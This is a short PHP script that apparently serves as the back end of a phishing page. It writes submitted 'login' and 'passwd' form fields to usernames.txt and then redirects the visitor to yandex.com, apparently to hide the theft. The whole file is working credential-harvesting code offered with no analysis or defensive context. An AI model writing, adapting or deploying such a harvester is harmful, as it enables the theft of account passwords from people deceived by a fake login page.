<?php

file_put_contents("usernames.txt", "Account: " . $_POST['login'] . " Pass: " . $_POST['passwd'] . "\n", FILE_APPEND);
ob_flush();
flush();
header('Location: https://yandex.com');
exit();
